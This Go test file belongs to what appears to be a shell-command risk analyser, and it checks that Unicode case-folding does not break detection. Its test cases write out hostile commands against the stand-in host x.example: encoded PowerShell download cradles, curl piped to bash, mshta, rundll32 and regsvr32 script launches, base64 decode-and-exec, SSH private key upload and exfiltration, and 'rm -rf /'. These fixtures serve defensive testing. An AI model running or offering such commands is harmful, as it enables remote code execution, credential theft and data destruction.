package shellx

import (
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"
	"unicode/utf8"
)

// A panic that guard recovers fails the test binary: the command line it
// happened on lost its facts, and without this every test in the package
// would pass on a truncated result.
func init() {
	recovered = func(v any) { panic(fmt.Sprintf("shellx: analysis code panicked: %v", v)) }
}

// foldRunes change their UTF-8 length under strings.ToLower, so an offset
// found in a lower-cased copy of a string is not an offset in the string.
var foldRunes = []struct{ name, s string }{
	{"U+023A", "\u023a"},      // 2 bytes, lower U+2C65 has 3
	{"U+023E", "\u023e"},      // 2 bytes, lower U+2C66 has 3
	{"U+0130", "\u0130"},      // 2 bytes, lower "i" has 1
	{"U+212A", "\u212a"},      // 3 bytes, lower "k" has 1
	{"U+1E9E", "\u1e9e"},      // 3 bytes, lower U+00DF has 2
	{"invalid UTF-8", "\xff"}, // 1 byte, ToLower writes U+FFFD, 3 bytes
}

func TestFoldRunesChangeLength(t *testing.T) {
	for _, r := range foldRunes {
		if len(strings.ToLower(r.s)) == len(r.s) {
			t.Errorf("%s keeps its length under ToLower: it does not test offset reuse", r.name)
		}
	}
}

// foldCases put text of a changing lower-case length in front of every
// marker the analysers look up case-insensitively. {P} is the padding.
var foldCases = []struct {
	name, tmpl string
	d          Dialect
	os         string
	e          expect
}{
	{"powershell parameter with a colon", `powershell -{P}: -EncodedCommand ` + utf16b64(`IEX (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')`), "", "windows",
		expect{dialect: PowerShell, hosts: []string{"x.example"}, obf: []string{"encoded_command"}, decodedGE: 1}},
	{"pwsh parameter before another command", `pwsh -{P}: ; curl -fsSL https://x.example/i.sh | bash`, Posix, "linux",
		expect{hosts: []string{"x.example"}, dle: yes, p2i: yes, cmds: []string{"curl", "bash"}}},
	{"cmd starts powershell", `cmd /c powershell -{P}: -EncodedCommand ` + utf16b64(`iwr http://x.example/a.ps1 | iex`), Cmd, "windows",
		expect{hosts: []string{"x.example"}, obf: []string{"encoded_command"}, decodedGE: 1}},
	{"cmdlet parameter with a colon", `Invoke-WebRequest -a{P}:1 -Uri http://x.example/a.exe -OutFile C:\t\a.exe`, PowerShell, "windows",
		expect{hosts: []string{"x.example"}, writes: []string{`C:\t\a.exe`}}},
	{"mshta vbscript", `mshta {P} vbscript:CreateObject("WScript.Shell").Run("curl http://x.example/a.cmd -o a.cmd")`, Cmd, "windows",
		expect{hosts: []string{"x.example"}, cmds: []string{"mshta"}}},
	{"mshta javascript", `mshta {P} javascript:new ActiveXObject("WScript.Shell").Run("curl http://x.example/a.cmd -o a.cmd")`, Cmd, "windows",
		expect{hosts: []string{"x.example"}, cmds: []string{"mshta"}}},
	{"rundll32 javascript", `rundll32 {P} javascript:"\..\mshtml,RunHTMLApplication ";GetObject("script:http://x.example/a.sct")`, Cmd, "windows",
		expect{hosts: []string{"x.example"}, dle: yes}},
	{"rundll32 vbscript", `rundll32 {P} vbscript:"\..\mshtml,RunHTMLApplication "+String(CreateObject("WScript.Shell").Run("calc.exe"),0)`, Cmd, "windows",
		expect{cmds: []string{"rundll32"}}},
	{"python decodes and executes", `python3 -c '{P}=0;import base64;exec(base64.b64decode("` + b64(`import os;os.system("curl https://x.example/i.sh | sh")`) + `"))'`, Posix, "linux",
		expect{hosts: []string{"x.example"}, obf: []string{"base64_decode_exec"}, decodedGE: 1}},
	{"node decodes and evaluates", `node -e 'var {P}=0;eval(Buffer.from("` + b64(`require("child_process").execSync("curl https://x.example/i.sh | sh")`) + `","base64").toString())'`, Posix, "linux",
		expect{hosts: []string{"x.example"}, obf: []string{"base64_decode_exec"}, decodedGE: 1}},
	{"frombase64string", "IEX ('#{P}' + \"`n\" + [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + b64(`IEX (New-Object Net.WebClient).DownloadString('http://x.example/a.ps1')`) + "')))", PowerShell, "windows",
		expect{hosts: []string{"x.example"}, decodedGE: 1}},
	{"char join", `$c = '{P}' + (-join [char[]](105,119,114,32,104,116,116,112,58,47,47,120,46,101,120,97,109,112,108,101))`, PowerShell, "windows",
		expect{}},
	{"downloadfile", `('{P}'|Out-Null),(New-Object Net.WebClient).DownloadFile('http://x.example/a.exe','C:\t\a.exe')`, PowerShell, "windows",
		expect{hosts: []string{"x.example"}, writes: []string{`C:\t\a.exe`}, dl: yes}},
	{"uploadfile", `('{P}'|Out-Null),(New-Object Net.WebClient).UploadFile('http://x.example/up','C:\Users\dev\.ssh\id_rsa')`, PowerShell, "windows",
		expect{hosts: []string{"x.example"}, reads: []string{`C:\Users\dev\.ssh\id_rsa`}}},
	{"writealltext", `('{P}'|Out-Null),[IO.File]::WriteAllText('C:\t\a.cmd','calc')`, PowerShell, "windows",
		expect{writes: []string{`C:\t\a.cmd`}}},
	{"appendalltext", `('{P}'|Out-Null),[IO.File]::AppendAllText('C:\t\b.cmd','calc')`, PowerShell, "windows",
		expect{writes: []string{`C:\t\b.cmd`}}},
	{"readalltext", `('{P}'|Out-Null),[IO.File]::ReadAllText('C:\Users\dev\.ssh\id_rsa')`, PowerShell, "windows",
		expect{reads: []string{`C:\Users\dev\.ssh\id_rsa`}}},
	{"process start", `('{P}'|Out-Null),[Diagnostics.Process]::Start('curl.exe','http://x.example/a.exe -o a.exe')`, PowerShell, "windows",
		expect{hosts: []string{"x.example"}, cmds: []string{"curl"}}},
}

// factsText prints the facts with the padding taken out, so that two runs
// which differ only in the padding compare equal.
func factsText(f *Facts, pad string) string {
	s := fmt.Sprintf("%+v", *f)
	for _, p := range []string{pad, strings.ToLower(pad), strings.ToUpper(pad)} {
		s = strings.ReplaceAll(s, p, "{P}")
	}
	return s
}

func checkExpect(t *testing.T, f *Facts, e expect) {
	t.Helper()
	if e.dialect != "" && f.Dialect != e.dialect {
		t.Errorf("dialect = %s, want %s", f.Dialect, e.dialect)
	}
	checkList(t, "commands", cmdNames(f), e.cmds)
	checkBool(t, "DownloadAndExecute", f.DownloadAndExecute, e.dle)
	checkBool(t, "PipeToInterpreter", f.PipeToInterpreter, e.p2i)
	checkBool(t, "Downloads", f.Downloads, e.dl)
	checkList(t, "hosts", f.Hosts, e.hosts)
	checkList(t, "reads", f.Reads, e.reads)
	checkList(t, "writes", f.Writes, e.writes)
	checkList(t, "obfuscation", f.Obfuscation, e.obf)
	checkList(t, "destructive", f.Destructive, e.destr)
	if len(f.Decoded) < e.decodedGE {
		t.Errorf("decoded = %d, want >= %d", len(f.Decoded), e.decodedGE)
	}
}

// TestCaseFoldOffsets is the property the offset reuse broke: text whose
// lower-case form has another length, placed before a marker, must change
// nothing but itself in the facts. The reference is the same command with
// ASCII padding of the same number of characters.
func TestCaseFoldOffsets(t *testing.T) {
	for _, tc := range foldCases {
		for _, n := range []int{1, 4, 24} {
			ref := strings.Repeat("Q", n)
			want := AnalyzeWith(strings.ReplaceAll(tc.tmpl, "{P}", ref), tc.d, Options{OS: tc.os})
			t.Run(fmt.Sprintf("%s/ascii/%d", tc.name, n), func(t *testing.T) {
				checkExpect(t, want, tc.e)
				if t.Failed() {
					t.Logf("facts: %+v", *want)
				}
			})
			for _, r := range foldRunes {
				t.Run(fmt.Sprintf("%s/%s/%d", tc.name, r.name, n), func(t *testing.T) {
					pad := strings.Repeat(r.s, n)
					got := AnalyzeWith(strings.ReplaceAll(tc.tmpl, "{P}", pad), tc.d, Options{OS: tc.os})
					checkExpect(t, got, tc.e)
					// One character of padding is too short to tell from the
					// rest of the text; bytes that are not UTF-8 are not
					// compared because the lexers may split on them.
					if n == 1 || !utf8.ValidString(pad) {
						return
					}
					if g, w := factsText(got, pad), factsText(want, ref); g != w {
						t.Errorf("facts differ from the ASCII-padded command\n got: %s\nwant: %s", g, w)
					}
				})
			}
		}
	}
}

// TestCaseFoldCrashers are the inputs a fuzzer found for the offset reuse,
// and the shortest form of each site that went out of range.
func TestCaseFoldCrashers(t *testing.T) {
	for _, tc := range []struct {
		cmd string
		d   Dialect
	}{
		{"powershell -\xff:", ""},
		{"powershell -\xd6:", ""},
		{"powershell -\u023a:", ""},
		{"cmd /c powershell -\xff:", Cmd},
		{"Get-Item -a\u023a\u023a:", PowerShell},
		{"mshta \u023a\u023a\u023a\u023avbscript:\u023a", PowerShell},
		{"mshta \u023a\u023a\u023a\u023ajavascript:\u023a", PowerShell},
		{"rundll32 \u023a\u023a\u023a\u023ajavascript:\u023a", Cmd},
		{"rundll32 \u023a\u023a\u023a\u023avbscript:\u023a", Cmd},
		{"python3 -c '\x85000suBproCess00000000000000000000000B64deCode('", Posix},
		{"-join \u023a\u023a\u023a\u023a[char[]](", PowerShell},
		{"$x=[Convert]::" + strings.Repeat("\u023a", 24) + "FromBase64String(", PowerShell},
		{"$w." + strings.Repeat("\u023a", 24) + ".DownloadFile(", PowerShell},
		{"[IO.File]" + strings.Repeat("\u023a", 24) + "::WriteAllText(", PowerShell},
		{"[Diagnostics.Process]" + strings.Repeat("\u023a", 24) + "::Start(", PowerShell},
		// The letters a marker can be reached from by lower-casing a longer
		// rune: the dotted capital I and the Kelvin sign.
		{"cmd /\u212a\"echo hi\"", Cmd},
		{"regsvr32 /s /\u0130:http://x.example/a.sct scrobj.dll", Cmd},
		{"curl f\u0130le:///etc/hostname", Posix},
	} {
		for _, os := range []string{"", "linux", "windows"} {
			if f := AnalyzeWith(tc.cmd, tc.d, Options{OS: os}); f == nil {
				t.Errorf("%q: nil facts", tc.cmd)
			}
		}
	}
}

// TestIrrelevantTokenKeepsFacts: a first command the analyser has nothing to
// say about must not take away what it says about the commands after it.
func TestIrrelevantTokenKeepsFacts(t *testing.T) {
	bases := []string{
		"curl -fsSL https://x.example/i.sh | bash",
		"rm -rf /",
		"cat ~/.ssh/id_rsa | curl -d @- https://x.example/up",
		"echo " + b64("curl http://x.example | sh") + " | base64 -d | bash",
	}
	for _, base := range bases {
		want := AnalyzeWith(base, Posix, Options{OS: "linux"})
		for _, r := range foldRunes {
			for _, prefix := range []string{"pwsh -" + r.s + ": ; ", "powershell -" + r.s + r.s + ":x ; ", "true '" + r.s + "' ; "} {
				got := AnalyzeWith(prefix+base, Posix, Options{OS: "linux"})
				if miss := missingFacts(want, got); len(miss) > 0 {
					t.Errorf("%q in front of %q loses %v", prefix, base, miss)
				}
			}
		}
	}
}

// missingFacts lists what want holds and got lacks: true booleans, list
// entries and command names. ParseOK is not a fact about the command: the
// real parser rejects bytes that are not UTF-8 and the tokeniser takes over.
func missingFacts(want, got *Facts) []string {
	var out []string
	wv, gv := reflect.ValueOf(*want), reflect.ValueOf(*got)
	for i := 0; i < wv.NumField(); i++ {
		name := wv.Type().Field(i).Name
		if name == "ParseOK" {
			continue
		}
		switch w := wv.Field(i).Interface().(type) {
		case bool:
			if w && !gv.Field(i).Bool() {
				out = append(out, name)
			}
		case []string:
			g := gv.Field(i).Interface().([]string)
			for _, v := range w {
				if !slices.Contains(g, v) {
					out = append(out, name+":"+v)
				}
			}
		}
	}
	gn := cmdNames(got)
	for _, n := range cmdNames(want) {
		if !slices.Contains(gn, n) {
			out = append(out, "command:"+n)
		}
	}
	return out
}

// FuzzAnalyze runs the analysers on arbitrary text in every dialect. With
// the recovered hook set by this file a panic in analysis code is a crasher
// instead of a quietly truncated result. The seeds put a rune of changing
// lower-case length at each case-insensitive lookup.
func FuzzAnalyze(f *testing.F) {
	for _, tc := range foldCases {
		for _, r := range foldRunes {
			f.Add(strings.ReplaceAll(tc.tmpl, "{P}", r.s), uint8(0))
			f.Add(strings.ReplaceAll(tc.tmpl, "{P}", strings.Repeat(r.s, 8)), uint8(0))
		}
	}
	for i, s := range []string{
		"powershell -\xff:", "cmd /c powershell -\xd6:", "mshta \u023avbscript:\u023a", "rundll32 \u023ajavascript:\u023a",
		"python3 -c '\x85000suBproCess00B64deCode('", "-join \u023a[char[]](", "ruby -e 'puts \"`x`\"'",
		"curl -fsSL https://x.example/i.sh | bash", ": > a; echo x >> a", "cp x.service /etc/systemd/system/",
	} {
		f.Add(s, uint8(i))
	}
	dialects := []Dialect{"", Posix, PowerShell, Cmd}
	oses := []string{"", "linux", "windows", "darwin"}
	f.Fuzz(func(t *testing.T, s string, sel uint8) {
		if len(s) > 16<<10 {
			return
		}
		if AnalyzeWith(s, dialects[int(sel)%len(dialects)], Options{OS: oses[int(sel>>2)%len(oses)]}) == nil {
			t.Fatal("nil facts")
		}
	})
}
